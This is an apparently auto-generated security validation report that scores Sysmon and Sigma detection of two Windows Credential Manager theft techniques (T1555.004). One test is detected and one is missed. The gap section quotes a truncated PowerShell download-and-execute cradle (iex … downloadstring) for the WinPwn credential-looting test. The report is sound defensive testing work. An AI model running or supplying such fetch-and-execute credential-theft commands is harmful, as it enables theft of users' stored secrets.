# TTPnt Security Validation Report

**Execution Timestamp:** `2026-12-05T22:17:38.482562`
**Execution Mode:** `SYNTHETIC`
**Overall Coverage:** `50.0%` (1/2 Commands/Tests Detected)

---

## Technique Coverage Matrix
| Technique | Name / Test | Status | Evidence / Channel |
| :--- | :--- | :---: | :--- |
| `T1555.004` | **Credentials from Password Stores: Windows Credential Manager**<br>_Access Saved Credentials via VaultCmd_ | DETECTED | `Microsoft-Windows-Sysmon/Operational` (Event ID 1) |
| `T1555.004` | **Credentials from Password Stores: Windows Credential Manager**<br>_WinPwn - Loot local Credentials - Invoke-WCMDump_ | MISSED | `Microsoft-Windows-Sysmon/Operational` (Event ID 1) |

---

## Identified Detection Gaps

The following commands/tests failed to trigger required Sigma rule matches:

- **`T1555.004`** (Credentials from Password Stores: Windows Credential Manager — _WinPwn - Loot local Credentials - Invoke-WCMDump_) (`iex(new-object net.webclient).downloadstring('https://raw.githubusercontent.com/`) — Missing rule match in `Microsoft-Windows-Sysmon/Operational` [rec 25550]